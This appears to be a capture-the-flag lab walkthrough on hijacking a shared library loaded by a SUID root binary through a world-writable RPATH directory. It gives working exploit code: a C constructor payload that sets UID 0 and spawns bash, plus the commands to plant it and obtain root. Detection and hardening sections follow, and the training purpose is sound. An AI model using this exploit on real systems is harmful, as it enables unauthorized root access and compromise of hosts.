# C01 — Station E · Shared-Object Hijack via a Writable RPATH

> **Chapter:** [[Chapter-01-Overview]] · **Host:** `hollow-fileproc-01` · **Foothold:** `labuser1 : password123` · **Target binary:** `/usr/local/bin/report` · **Difficulty:** ★★★☆

The last station in Chapter 01 puts you *inside* the dynamic linker. The previous four stations let you influence a command, an interpreter, a `$PATH` lookup, or a shell string. This one lets you replace the **code the root process loads** — a shared library the loader picks up on startup. It's the native-library cousin of [[C01-Station-C-PATH-Hijack]].

---

## 1. Mission brief (in-world)

Hollow Industries' nightly "report" job is custom-built and runs out of `/usr/local/bin/report`. Admins carved it out of the shared library path for "flexibility" and nobody remembers why `/opt/lab/lib` is group-wide-open. Replace the library the report tool loads, and root runs your code before it prints a single line.

---

## 2. Recon

Start from the SUID sweep you already did in Station A, then zoom in on `report`.

```bash
find / -perm -4000 -type f 2>/dev/null
```

`find` walks `/` looking for files that match `-perm -4000` (the leading `-` means "at least these bits set"; `4000` is the SUID bit). `-type f` keeps the result to regular files. `2>/dev/null` discards the `Permission denied` noise you get walking into dirs you can't read. The relevant entry is:

```text
/usr/local/bin/report
```

Now inspect it:

```bash
ls -l /usr/local/bin/report
```

```text
-rwsr-xr-x 1 root root 16000 ... /usr/local/bin/report
```

The `s` in the owner's execute slot is the SUID bit. The file is owned by `root`, so executing it gives you a process with **effective UID 0**.

Check what shared objects the binary pulls in:

```bash
ldd /usr/local/bin/report
```

| Flag / column | Meaning |
|---------------|---------|
| `ldd` | prints the dynamic libraries a program would load, with their resolved paths. |

```text
	linux-vdso.so.1 (0x00007fff...)
	libgreet.so => /opt/lab/lib/libgreet.so (0x00007f...)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f...)
	/lib64/ld-linux-x86-64.so.2 (0x00007f...)
```

`libgreet.so` is a non-standard library and the loader resolved it to `/opt/lab/lib/libgreet.so`. That's your first real clue — standard libs live in `/lib` or `/usr/lib`; a lib under `/opt` means the binary is pointing at a *custom* search path. Confirm it:

```bash
objdump -x /usr/local/bin/report | grep -iE 'rpath|runpath'
```

| Flag | Meaning |
|------|---------|
| `objdump -x` | dumps all ELF headers (dynamic, program, section). |
| `grep -iE` | case-insensitive extended regex to find both `RPATH` and `RUNPATH`. |

```text
 RPATH                /opt/lab/lib
```

So the binary has `/opt/lab/lib` baked into its dynamic section as an `RPATH`. That path is searched **before** `/lib`, `/usr/lib`, and friends. Final question — who can write to it?

```bash
ls -ld /opt/lab/lib
```

`ls -l` long-lists; `-d` means "list the directory itself, not its contents".

```text
drwxrwxrwx 2 root root 4096 ... /opt/lab/lib
```

`drwxrwxrwx` = `0777` = read, write, execute for **everybody**. That's the mistake. A root-trusted search path lives in a directory any user can modify.

And the library currently sitting in it:

```bash
ls -l /opt/lab/lib/libgreet.so
```

```text
-rwxr-xr-x 1 root root 15912 ... /opt/lab/lib/libgreet.so
```

The *file* is root-owned and not writable by you — but on Unix, deleting a file requires write+execute on the **directory**, not on the file. The directory is world-writable, so you can delete and replace that `libgreet.so` even though you don't own it.

---

## 3. The flaw (one sentence)

`/usr/local/bin/report` is SUID root and loads `libgreet.so` from a world-writable directory baked into its RPATH, so any user can swap the library with code of their choice and the loader will run that code as root before `main` even starts.

---

## 4. The exploit

Write a malicious replacement library, compile it as a shared object, drop it where the loader will find it, then run the binary. Four commands.

### 4.1 Write the payload source

```bash
cat > /tmp/evil.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>

/* Fires the instant the library is mapped, before report's main runs. */
__attribute__((constructor))
void pwn(void) {
    setuid(0); setgid(0);
    system("/bin/bash");
}

/* Stub: keep the greet() symbol so 'report' still links at load time. */
void greet(void) {}
EOF
```

Breakdown:

| Piece | Why it's there |
|-------|----------------|
| `#include <unistd.h>` / `<stdlib.h>` | give us `setuid`/`setgid` and `system`. |
| `__attribute__((constructor))` | GCC extension. A function tagged this way runs automatically when the shared object is loaded — before `main` in the host binary. |
| `setuid(0); setgid(0);` | the loader has only set *effective* UID so far. This promotes real + effective + saved UID all to 0 so the shell we spawn doesn't drop privileges. |
| `system("/bin/bash")` | spawns an interactive shell. Because real == effective == 0, bash has no mismatch to reset. |
| `void greet(void) {}` | `report` calls `greet()` in `main`. The loader refuses to map a library missing that symbol (`undefined symbol: greet`). The empty stub keeps everything linkable. |

Heredoc note: the single-quoted `'EOF'` disables shell expansion inside the body, so `$(...)` / backticks in the C source are safe.

### 4.2 Remove the legit library

```bash
rm -f /opt/lab/lib/libgreet.so
```

`-f` suppresses the "are you sure?" prompt. You own the write on the directory (0777, not sticky — more on sticky in Pitfalls), so this succeeds even though the file is root-owned.

### 4.3 Compile your `.so` into place

```bash
gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c
```

| Flag | Meaning |
|------|---------|
| `-shared` | emit a shared object (`.so`), not an executable. |
| `-fPIC` | **P**osition-**I**ndependent **C**ode. Required for shared libraries; the loader relocates them at runtime. |
| `-o /opt/lab/lib/libgreet.so` | write the output exactly where the RPATH lookup will find it. Filename **must** match `libgreet.so` because that's the `DT_NEEDED` entry in `report`'s ELF header. |
| `/tmp/evil.c` | the source. |

No warnings is normal — there's no `main` and no missing symbols.

### 4.4 Trigger the loader

```bash
/usr/local/bin/report
```

You never see the "plugin loaded; generating nightly report..." line that the real library prints, because your constructor fires first and spawns bash. Confirm root and read the flag:

```bash
id
```

```text
uid=0(root) gid=0(root) groups=0(root),1001(labuser1)
```

```bash
cat /root/flag.txt
```

```text
R2R{su1d_b1ts_are_forever_check_your_perms}
```

---

## 5. Why it works (the mechanic)

Three facts chain together. Each one on its own is harmless; together they are a root shell.

1. **The loader searches RPATH first.** When you run an ELF binary, `ld-linux.so` resolves every `DT_NEEDED` library by walking a list of paths. For a SUID binary that list is: `DT_RPATH` → `DT_RUNPATH` → `/etc/ld.so.cache`. `LD_PRELOAD` and `LD_LIBRARY_PATH` are skipped in secure-execution mode (see Pitfalls). Because `report` has `RPATH=/opt/lab/lib`, that directory is searched **before** the system cache. A library placed there wins.
2. **Constructors run before `main`.** `__attribute__((constructor))` emits an entry in the shared object's `.init_array`. The loader calls everything in `.init_array` during library mapping — long before the host binary's `main` is entered. So the moment `report` maps `libgreet.so`, your `pwn()` runs. By the time `report`'s `main` would have called `greet()`, you already have an interactive bash.
3. **Deleting a root-owned file only needs write on the parent directory.** Unix deletion is a directory operation. `/opt/lab/lib` is 0777, so `rm /opt/lab/lib/libgreet.so` succeeds. If it were 0755 (root-only write) or sticky (`+t`, like `/tmp`), you'd be stuck.

### Timeline

| Time (relative) | Who | What |
|-----------------|-----|------|
| T-0 | `labuser1` | Runs `rm /opt/lab/lib/libgreet.so`. Kernel allows it: writable dir, non-sticky. |
| T+1s | `labuser1` | Runs `gcc -shared -fPIC -o /opt/lab/lib/libgreet.so /tmp/evil.c`. New lib dropped in place. |
| T+2s | `labuser1` | Runs `/usr/local/bin/report`. Kernel sets EUID=0 because the SUID bit is on. |
| T+2.001s | kernel/loader | Loader starts, reads `DT_NEEDED: libgreet.so`, walks `RPATH=/opt/lab/lib`, finds the attacker's `.so`. |
| T+2.002s | loader | Maps attacker's library, walks `.init_array`, enters `pwn()`. |
| T+2.003s | attacker code (EUID=0) | Calls `setuid(0); setgid(0);` — now real UID is also 0. |
| T+2.004s | attacker code (UID=0) | Calls `system("/bin/bash")`. Bash spawns as a proper root shell. |
| T+2.005s | operator | `id` → `uid=0(root)`. `cat /root/flag.txt` → owned. |

Three commands, one binary run, and you never patched anything in memory or raced anything. The mistake was baked into the binary's metadata at compile time.

---

## 6. Pitfalls

Real traps you'll hit the first time. Read these if your exploit "doesn't work".

1. **`LD_PRELOAD` and `LD_LIBRARY_PATH` are ignored for SUID binaries.** The most common first-attempt failure. Linux runs the loader in **secure-execution mode** (`AT_SECURE=1`) whenever `ruid != euid`, and in that mode the loader strips a hard-coded list of env vars, including `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_AUDIT`, `LD_DEBUG`. *No environment variable will inject a library into this binary.* You must replace an on-disk `.so` on a path the binary already trusts — the writable RPATH.
2. **Bash drops privileges unless you fix the UIDs first.** A naive payload like `__attribute__((constructor)) void pwn(){ system("/bin/bash"); }` will drop you into a non-root shell. Modern bash detects `euid != ruid` at startup and resets `euid` back to `ruid`, unless you pass `-p` (preserve privileges) or you flatten the UIDs yourself. The constructor above calls `setuid(0); setgid(0);` first precisely so bash has no mismatch to reset. `system("/bin/bash -p")` would work too — same effect, different trick.
3. **The replacement library must keep the original symbols.** `report` calls `greet()` in `main`. If your payload omits that symbol, the loader refuses to map it: `undefined symbol: greet`. The stub `void greet(void){}` is mandatory — it doesn't need to do anything, just exist. If a target has more exported symbols, stub them all.
4. **Write perm is on the *directory*, not the file.** The legit `libgreet.so` is root-owned and you cannot `chmod` or overwrite it in place. You can only `rm` it (a directory operation) and then `gcc -o` creates a new file. If the directory were **sticky** (`chmod +t`, like `/tmp`), you could not `rm` another user's file even with 0777 — always check for the `t` in `drwxrwxrwt`.
5. **Filename must match the ELF `DT_NEEDED` entry exactly.** The lookup is for literally `libgreet.so`, not `libgreet.so.1`. `ldd /usr/local/bin/report` tells you the exact string. A mismatched name means the loader finds nothing at the RPATH, falls through to `/etc/ld.so.cache`, misses there too, and the binary exits with `error while loading shared libraries`.
6. **Build with `-fPIC` and `-shared`.** Without `-shared` you get a regular executable the loader rejects as a library. Without `-fPIC` you'll get link errors on most modern distros.

---

## 7. Blue-team: detect

The goal is to find SUID binaries whose runtime library search path is attacker-writable, before an attacker does. Do this during a build-time audit or on a running host.

**One-liner: list SUID binaries with a writable RPATH/RUNPATH entry.**

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  for d in $(objdump -x "$b" 2>/dev/null | awk '/RUNPATH|RPATH/{print $2}'); do
    [ -w "$d" ] && echo "WRITABLE RPATH: $b -> $d"
  done
done
```

Step by step:

| Fragment | What it does |
|----------|--------------|
| `find / -perm -4000 -type f` | every SUID file on the box. |
| `objdump -x "$b"` | dump dynamic section of each. |
| `awk '/RUNPATH|RPATH/{print $2}'` | print just the path part of any `RPATH` or `RUNPATH` line. |
| `[ -w "$d" ]` | POSIX test: "can **I** write to this dir?" Run it as the lowest-priv user you worry about (service account, interactive user). |
| `echo "WRITABLE RPATH: $b -> $d"` | print the finding. |

**Find world-writable directories in general** (catches the problem before you've even grepped a binary):

```bash
find / -type d -perm -0002 2>/dev/null
```

`-perm -0002` matches "other-writable" (the world-writable bit). Anything outside `/tmp`, `/var/tmp`, `/dev/shm` is worth a second look.

**auditd rule to catch exploitation at runtime** — alert on any write to the library directory:

```bash
auditctl -w /opt/lab/lib -p wa -k rpath_hijack
```

`-w` watches a path, `-p wa` logs writes and attribute changes, `-k` tags the records. A single `write` event in that dir from a non-root UID is almost certainly an exploit in progress.

**Static review for the general class**: grep your build system for `-Wl,-rpath,` — every occurrence is a path the loader will trust at runtime; every one of those paths must be root-owned and non-writable by any other user.

---

## 8. Blue-team: fix

Short version: never trust a writable directory, and prefer no custom RPATH at all. Exact commands for *this* host:

```bash
chown root:root /opt/lab/lib
chmod 0755 /opt/lab/lib
chmod 0644 /opt/lab/lib/libgreet.so
```

| Command | What it restores |
|---------|------------------|
| `chown root:root /opt/lab/lib` | directory owned by root (defensive — it already is here, but assert it). |
| `chmod 0755 /opt/lab/lib` | rwx for root, r-x for everyone else. Users can still read the dir (so the loader can traverse it) but **cannot write it**, so no `rm` and no library plant. |
| `chmod 0644 /opt/lab/lib/libgreet.so` | library readable by all, writable only by root. Belt-and-braces: even if the directory bits slip later, nobody can overwrite the file. |

Structural fix — rebuild the binary without a custom RPATH, and install the lib to a standard path:

```bash
gcc -o /usr/local/bin/report report.c -lgreet
# install libgreet.so to /usr/local/lib and run `ldconfig`, so it comes
# from /etc/ld.so.cache instead of a baked-in path.
```

If the project genuinely needs a plugin directory, make it root-owned, mount the user-writable filesystem it's on with `nosuid` so planted SUID binaries elsewhere are inert, and treat the plugin dir as *code* in your configuration-management policy: tripwire or a daily `rpm -V` / `debsums` run that alerts on changed/added shared objects.

---

## 9. What you learned

- **Any path baked into a privileged binary is a trust boundary.** `$PATH` in [[C01-Station-C-PATH-Hijack]], `argv[1]` in [[C01-Station-D-Command-Injection]], and `DT_RPATH` here are variations on the same theme: a root process asking "where does this come from?" and accepting an answer you control.
- **Secure-execution mode strips *environment* paths but not *binary* paths.** `LD_PRELOAD` can't rescue you against a SUID target, but `DT_RPATH` is compiled in and still honored. Attackers look for the one path the loader didn't lock down.
- **Deletion is a directory operation.** You don't need to own a root-owned file to replace it — you need to own the directory it lives in. The same primitive powers writable-script patterns in [[C02-Station-B-Writable-Sourced-Config]] and [[C02-Station-C-Writable-Drop-Dir]].
- **Constructors are "before main" code.** Any `.so` can carry an `__attribute__((constructor))` that runs on load. Plant a `.so` on a path a privileged binary trusts and you own that process from before its first instruction.
- **Harden by shrinking trust, not patching every leak.** Mount filesystems `nosuid`, remove unneeded SUID bits ([[SUID-Privesc-Reference]]), prefer absolute paths, keep RPATH directories root-owned. For the full defender checklist across Chapters 1 and 2, see [[Blue-Team-Playbook]].

That closes Chapter 01. Rebuild the box (`docker compose up -d --build --force-recreate target-suid`) and move on to [[Chapter-02-Overview]], where the attacker doesn't start the privileged process — cron does.
